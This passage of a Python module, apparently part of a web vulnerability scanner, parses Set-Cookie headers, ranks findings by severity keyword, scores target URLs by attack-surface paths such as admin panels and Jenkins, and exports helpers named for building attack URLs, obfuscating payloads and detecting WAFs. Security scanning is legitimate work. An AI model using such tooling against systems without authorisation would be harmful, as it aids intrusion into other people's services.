    """把 `Set-Cookie` 头解析成**逐条** cookie 字符串（保留原始属性文本）。

    多 cookie 合并进同一个头（HTTP/2 或部分中间件会这样）时也能正确切分。
    刻意不返回 `{name: value}` 字典：调用方需要判断 `Secure`/`HttpOnly`/`SameSite`
    这些**属性**是否存在，字典会把它们丢掉。
    """
    text = str(header_value or "")
    if not text.strip():
        return []
    cookies: List[str] = []
    current: List[str] = []
    for chunk in text.split(","):
        if _looks_like_cookie_start(chunk):
            if current:
                cookies.append(",".join(current).strip())
            current = [chunk]
        elif current:
            # 属于上一条 cookie 的续行（典型：`Expires=Wed, 21 Oct …` 的后半段）
            current.append(chunk)
        # 开头就没有 cookie 起点、也不在任何 cookie 内 ⇒ 丢弃（如纯垃圾片段）
    if current:
        cookies.append(",".join(current).strip())
    return [c for c in cookies if "=" in c]


def load_cookie_file(cookie_path: str) -> Dict[str, str]:
    cookies = {}
    try:
        with open(cookie_path, 'r', encoding='utf-8') as f:
            for line in f:
                line = line.strip()
                if '=' in line:
                    k, v = line.split('=', 1)
                    cookies[k.strip()] = v.strip()
    except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
        audit_suppressed()
    return cookies


def classify_severity(vuln_type: str, evidence: str = "", payload: str = "") -> str:
    vuln_lower = vuln_type.lower()
    evidence_lower = evidence.lower()

    critical_keywords = ['rce', '命令执行', '代码执行', '命令注入', 'cmdi', 'sql注入', 'sqli', '认证绕过', 'auth bypass', 'log4shell', 'jndi', '反序列化', 'deserialization', '权限提升', '越权', '越权访问', '权限绕过']
    if any(kw in vuln_lower or kw in evidence_lower for kw in critical_keywords):
        return "Critical"

    high_keywords = ['xss', '跨站脚本', 'ssrf', '敏感文件', 'file read', 'idor', '目录遍历', 'path traversal', '文件读取', 'git配置泄露', 'phpinfo', 'nginx状态']
    if any(kw in vuln_lower or kw in evidence_lower for kw in high_keywords):
        return "High"

    medium_keywords = ['csrf', 'open redirect', '开放重定向', '信息泄露', 'info leak', '缓存', 'csp', '安全头', 'security header', 'nosql', 'graphql注入', '参数污染', 'parameter pollution', '默认凭证', '文件上传', 'upload', 'cors']
    if any(kw in vuln_lower or kw in evidence_lower for kw in medium_keywords):
        return "Medium"

    info_keywords = ['graphql endpoint', 'graphiql', 'playground', 'jwt parse', '信息', 'info', 'endpoint', 'swagger', 'openapi', 'api-docs', 'graphql']
    if any(kw in vuln_lower or kw in evidence_lower for kw in info_keywords):
        return "Info"

    return "Low"


@lru_cache(maxsize=settings.lru_cache_maxsize)
def score_asset_value_cached(
    url: str,
    status: int,
    content_type: str,
    content_length: int,
    tech_tuple: tuple = (),
    headers_tuple: tuple = ()
) -> int:
    score = 0

    if 200 <= status < 300:
        score += 20
    elif status in (401, 403):
        score += 15
    elif status == 404:
        score += 5
    else:
        score += 10

    if headers_tuple:
        headers = dict(headers_tuple)
        if headers.get('X-Powered-By') or headers.get('Server'):
            score += 8
        if headers.get('Set-Cookie'):
            score += 7

    keywords = ['api', 'admin', 'login', 'upload', 'dashboard', 'console',
                'config', 'system', 'gateway', 'portal', 'docs', 'swagger',
                'graphql', 'wp-admin', 'manage', 'panel', 'cpanel', 'git',
                'jenkins', 'grafana', 'prometheus', 'metrics', 'actuator']
    url_lower = url.lower()
    keyword_score = sum(15 if kw in url_lower else 0 for kw in keywords)
    score += min(25, keyword_score)

    if tech_tuple:
        score += min(15, len(tech_tuple) * 3)

    if '?' in url and '=' in url:
        score += 10
    if url.count('/') >= 4:
        score += 5

    if 2000 <= content_length <= 50000:
        score += 10
    elif 500 < content_length < 2000:
        score += 6
    elif content_length > 50000:
        score += 4
    elif content_length < 200:
        score += 2

    return min(100, score)


def score_asset_value(url, status=200, content_type='', content_length=0, tech_stack=None, headers=None):
    tech_tuple = tuple(tech_stack) if tech_stack else ()
    headers_tuple = tuple(sorted(headers.items())) if headers else ()
    return score_asset_value_cached(url, status, content_type, content_length, tech_tuple, headers_tuple)


# ============================================================
# 原子写（2026-10-04）
# ============================================================
def atomic_write_text(path, text: str, encoding: str = "utf-8") -> str:
    """原子写文本：先写同目录唯一名 `.tmp`，再 `os.replace` 覆盖目标。

    为什么必须有（本项目已实测踩坑）：裸 `open(path, "w")` 会**立即截断**目标
    文件、再增量写，中途异常 / 中断 / 磁盘满 ⇒ 目标位置留**半截文件**。而消费方
    （扫描主报告 → `detect_regression` / `failure_rootcause_audit` / `engine_audit` /
    `run_code_audit` 一律 `glob("report_*.json")` + mtime 排序取最新）**无法分辨**
    "半截" 与 "完整" ⇒ 会把坏文件当成最新报告选中，故障延迟到下游解析时才炸、
    且看不出是写入截断。范本：`ai/v100/bandit.py::save_state`、`_atomic_write_json`。

    - tmp 名带 PID：并发写同一文件时不抢同一 tmp，避免 Windows 上 `os.replace`
      前 tmp 被他人占用导致 `WinError 32`（与 `_atomic_write_json` 同约束）。
    - `flush` + `fsync`：确保数据真正落盘后再 replace（否则 replace 出来的可能
      仍是空文件——这正是"原子但丢数据"的假修复）。
    - 失败路径清 tmp 后**原样抛出**：写不出主产物必须让上层看见，绝不静默降级。
    """
    p = Path(path)
    tmp = p.with_name(f"{p.name}.{os.getpid()}.tmp")
    ok = False
    try:
        with open(tmp, "w", encoding=encoding) as fh:
            fh.write(text)
            fh.flush()
            os.fsync(fh.fileno())
        os.replace(str(tmp), str(p))
        ok = True
    finally:
        if not ok:
            try:
                tmp.unlink(missing_ok=True)
            except Exception:  # noqa: BLE001 - 清 tmp 失败绝不能盖掉原始异常
                pass
    return str(p)


# ============================================================
# 导出
# ============================================================
__all__ = [
    'async_get', 'async_post', 'async_put', 'async_delete', 'async_options',
    'sync_get', 'sync_post',
    'run_cmd_async',
    'get_tool_path', 'tool_exists',
    'resolve_hostnames',
    'detect_waf',
    'generate_mutated_requests',
    'build_attack_url', 'urlencode_payload',
    'limit_response_size', 'compress_http_response', 'clean_ai_json',
    'redact_secrets', 'REDACT_MASK',
    'obfuscate_payload', 'load_cookie_file', 'parse_set_cookie_header',
    'classify_severity',
    'score_asset_value',
    'get_shared_session', 'close_shared_session', 'shared_session_lease',
    'validate_safe_filename_fragment', 'kill_subprocess_on_timeout',
    'register_session', 'close_all_registered_sessions',
    'atomic_write_text',
    'mark_http_archive_candidate',
    'scrub_provider_terms',
]